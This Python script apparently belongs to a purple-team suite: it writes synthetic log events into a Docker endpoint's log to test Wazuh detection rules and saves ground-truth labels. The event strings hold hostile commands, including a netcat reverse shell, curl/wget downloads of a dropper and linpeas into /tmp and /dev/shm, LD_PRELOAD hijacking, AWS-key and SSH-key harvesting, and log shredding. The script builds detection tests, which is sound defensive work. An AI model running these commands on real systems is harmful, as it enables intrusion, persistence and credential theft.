#!/usr/bin/env python3
"""
Detection Hardening v2 Purple-Team Simulation Suite.

Tests ALL v2 rules natively through linux-endpoint-01 -> wazuh.manager:
  - Structured decoding (local_decoder.xml)
  - Off-allowlist login (T1078, CDB approved-admin-ips)
  - Stateful SSH brute-force burst (4 failures in 60s -> 100120; 1 typo stays level 3)
  - Encoded PowerShell / Base64 / Python one-liners (T1027, T1059.001)
  - File download staging into /tmp and /dev/shm (T1105)
  - Web-server shell spawn (T1190, T1059.004)
  - SUID abuse, Systemd persistence, LD_PRELOAD, Secret harvesting, Timestomp, Port scan
  - Routine daemon noise suppression (logrotate, aide, node_exporter, healthz, ansible/terraform -> level 3)
  - Multi-stage Kill Chain from 198.51.100.88 (triggers Level 14 rule 100140!)
"""

import json
import subprocess
import time
from datetime import datetime, timezone
from pathlib import Path

CONTAINER_NAME = "linux-endpoint-01"
LOG_PATH = "/var/log/soc-sim.log"
OUT_LABELS = Path(__file__).parent / "ground_truth_v2.json"

EVENTS = [
    # --- 1. Off-allowlist login (T1078 -> 100110) ---
    {"event_id": "V2-001", "event_type": "ssh_login", "mitre_id": "T1078", "ground_truth": "true_positive", "user": "ops-admin", "src_ip": "185.220.101.44", "parent": "sshd", "ticket": "none", "cmd": "Accepted password for ops-admin from unknown external IP"},
    # --- 2. Encoded commands (T1027 / T1059.001 -> 100111) ---
    {"event_id": "V2-002", "event_type": "shell_exec", "mitre_id": "T1027", "ground_truth": "true_positive", "user": "dev", "src_ip": "10.10.2.15", "parent": "bash", "ticket": "none", "cmd": "pwsh -NoP -NonI -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"},
    {"event_id": "V2-003", "event_type": "shell_exec", "mitre_id": "T1027", "ground_truth": "true_positive", "user": "svc_web", "src_ip": "127.0.0.1", "parent": "sh", "ticket": "none", "cmd": "python3 -c 'import socket,subprocess,os; s=socket.socket()'"},
    # --- 3. Download & staging (T1105 -> 100112) ---
    {"event_id": "V2-004", "event_type": "tool_transfer", "mitre_id": "T1105", "ground_truth": "true_positive", "user": "svc_web", "src_ip": "91.214.124.8", "parent": "sh", "ticket": "none", "cmd": "curl -fsSL http://91.214.124.8/dropper.sh -o /tmp/.d && chmod +x /tmp/.d"},
    # --- 4. Web-server spawning shell (T1190 / T1059.004 -> 100113) ---
    {"event_id": "V2-005", "event_type": "shell_exec", "mitre_id": "T1190", "ground_truth": "true_positive", "user": "www-data", "src_ip": "194.26.135.99", "parent": "php-fpm", "ticket": "none", "cmd": "bash -c 'nc -e /bin/sh 194.26.135.99 9001'"},
    # --- 5. SUID abuse (T1548.001 -> 100114) ---
    {"event_id": "V2-006", "event_type": "sudo_exec", "mitre_id": "T1548.001", "ground_truth": "true_positive", "user": "intern01", "src_ip": "10.10.2.15", "parent": "bash", "ticket": "none", "cmd": "chmod 4755 /tmp/rootshell && find / -perm -4000 2>/dev/null"},
    # --- 6. Systemd persistence (T1543.002 -> 100115) ---
    {"event_id": "V2-007", "event_type": "shell_exec", "mitre_id": "T1543.002", "ground_truth": "true_positive", "user": "root", "src_ip": "185.220.101.44", "parent": "bash", "ticket": "none", "cmd": "tee /etc/systemd/system/sysupdate.service && systemctl enable sysupdate.service"},
    # --- 7. LD_PRELOAD hijack (T1574.006 -> 100116) ---
    {"event_id": "V2-008", "event_type": "shell_exec", "mitre_id": "T1574.006", "ground_truth": "true_positive", "user": "root", "src_ip": "185.220.101.44", "parent": "bash", "ticket": "none", "cmd": "echo /tmp/evil.so >> /etc/ld.so.preload"},
    # --- 8. Secret / key harvesting (T1552.001 -> 100117) ---
    {"event_id": "V2-009", "event_type": "cred_access", "mitre_id": "T1552.001", "ground_truth": "true_positive", "user": "intern01", "src_ip": "10.10.2.15", "parent": "bash", "ticket": "none", "cmd": "grep -rn AWS_SECRET_ACCESS_KEY /home/*/.env /home/*/.ssh/id_rsa"},
    # --- 9. Anti-forensics timestomp/shred (T1070.004 -> 100118) ---
    {"event_id": "V2-010", "event_type": "log_modify", "mitre_id": "T1070.004", "ground_truth": "true_positive", "user": "root", "src_ip": "185.220.101.44", "parent": "bash", "ticket": "none", "cmd": "shred -u /var/log/auth.log && touch -r /etc/hostname /tmp/backdoor"},
    # --- 10. Internal port scan (T1046 -> 100119) ---
    {"event_id": "V2-011", "event_type": "discovery_cmd", "mitre_id": "T1046", "ground_truth": "true_positive", "user": "svc_web", "src_ip": "127.0.0.1", "parent": "sh", "ticket": "none", "cmd": "nmap -sS -p 22,80,443,3306,5432 10.10.0.0/24"},
    # --- 11. Stateful SSH brute-force burst (4 failures from 45.155.205.91 -> 100120!) ---
    {"event_id": "V2-012", "event_type": "ssh_auth_failure", "mitre_id": "T1110.001", "ground_truth": "true_positive", "user": "root", "src_ip": "45.155.205.91", "parent": "sshd", "ticket": "none", "cmd": "Failed password for root (attempt 1)"},
    {"event_id": "V2-013", "event_type": "ssh_auth_failure", "mitre_id": "T1110.001", "ground_truth": "true_positive", "user": "root", "src_ip": "45.155.205.91", "parent": "sshd", "ticket": "none", "cmd": "Failed password for root (attempt 2)"},
    {"event_id": "V2-014", "event_type": "ssh_auth_failure", "mitre_id": "T1110.001", "ground_truth": "true_positive", "user": "root", "src_ip": "45.155.205.91", "parent": "sshd", "ticket": "none", "cmd": "Failed password for root (attempt 3)"},
    {"event_id": "V2-015", "event_type": "ssh_auth_failure", "mitre_id": "T1110.001", "ground_truth": "true_positive", "user": "root", "src_ip": "45.155.205.91", "parent": "sshd", "ticket": "none", "cmd": "Failed password for root (attempt 4)"},
    # --- 12. Multi-stage kill chain from 198.51.100.88 (triggers Level 14 rule 100140!) ---
    {"event_id": "V2-016", "event_type": "discovery_cmd", "mitre_id": "T1046", "ground_truth": "true_positive", "user": "svc_app", "src_ip": "198.51.100.88", "parent": "bash", "ticket": "none", "cmd": "nmap -Pn 10.10.1.0/24"},
    {"event_id": "V2-017", "event_type": "tool_transfer", "mitre_id": "T1105", "ground_truth": "true_positive", "user": "svc_app", "src_ip": "198.51.100.88", "parent": "bash", "ticket": "none", "cmd": "wget -q http://198.51.100.88/linpeas.sh -O /dev/shm/.lp && chmod +x /dev/shm/.lp"},
    # --- 13. Routine Benign Noise (ALL suppressed to Level 3 by child rules 100101 / 100130-100134!) ---
    {"event_id": "V2-018", "event_type": "ssh_auth_failure", "mitre_id": "T1110.001", "ground_truth": "false_positive", "user": "j.patel", "src_ip": "10.10.2.15", "parent": "sshd", "ticket": "none", "cmd": "Single password typo from corporate VPN"},
    {"event_id": "V2-019", "event_type": "log_modify", "mitre_id": "T1070.002", "ground_truth": "false_positive", "user": "root", "src_ip": "127.0.0.1", "parent": "logrotate", "ticket": "auto-logrotate", "cmd": "/usr/sbin/logrotate /etc/logrotate.d/rsyslog"},
    {"event_id": "V2-020", "event_type": "cred_access", "mitre_id": "T1003.008", "ground_truth": "false_positive", "user": "root", "src_ip": "127.0.0.1", "parent": "aide", "ticket": "auto-aide", "cmd": "AIDE baseline integrity check on /etc/passwd and /etc/shadow"},
    {"event_id": "V2-021", "event_type": "discovery_cmd", "mitre_id": "T1082", "ground_truth": "false_positive", "user": "monitoring", "src_ip": "10.10.0.12", "parent": "node_exporter", "ticket": "auto-monitoring", "cmd": "uname -r && df -h && free -m"},
    {"event_id": "V2-022", "event_type": "shell_exec", "mitre_id": "T1059.004", "ground_truth": "false_positive", "user": "sre-oncall", "src_ip": "10.10.3.8", "parent": "sshd", "ticket": "auto-healthcheck", "cmd": "curl -s http://localhost:8080/healthz"},
    {"event_id": "V2-023", "event_type": "cron_modify", "mitre_id": "T1053.003", "ground_truth": "false_positive", "user": "ops-admin", "src_ip": "10.10.1.20", "parent": "ansible-playbook", "ticket": "CHG-4110", "cmd": "Installed daily pg_backup.sh cron"},
    {"event_id": "V2-024", "event_type": "account_change", "mitre_id": "T1136.001", "ground_truth": "false_positive", "user": "ops-admin", "src_ip": "10.10.1.20", "parent": "terraform", "ticket": "CHG-4125", "cmd": "useradd -r -s /usr/sbin/nologin svc_metrics"},
]


def fmt(evt: dict, ts: str) -> str:
    return (
        f"{ts} linux-endpoint-01 soc-telemetry: "
        f"ID={evt['event_id']} EVENT={evt['event_type']} MITRE={evt['mitre_id']} "
        f"USER={evt['user']} SRC_IP={evt['src_ip']} PARENT={evt['parent']} "
        f"TICKET={evt['ticket']} CMD=\"{evt['cmd']}\""
    )


def main() -> None:
    ts = datetime.now(timezone.utc).strftime("%b %e %H:%M:%S")
    payload = "\n".join(fmt(e, ts) for e in EVENTS) + "\n"
    subprocess.run(
        ["docker", "exec", "-i", CONTAINER_NAME, "tee", "-a", LOG_PATH],
        input=payload,
        text=True,
        capture_output=True,
        check=True,
    )
    OUT_LABELS.write_text(json.dumps(EVENTS, indent=2) + "\n")
    print(f"[+] Injected {len(EVENTS)} v2 purple-team events into {CONTAINER_NAME}:{LOG_PATH}")
    print(f"[+] Saved ground truth labels to {OUT_LABELS}")


if __name__ == "__main__":
    main()
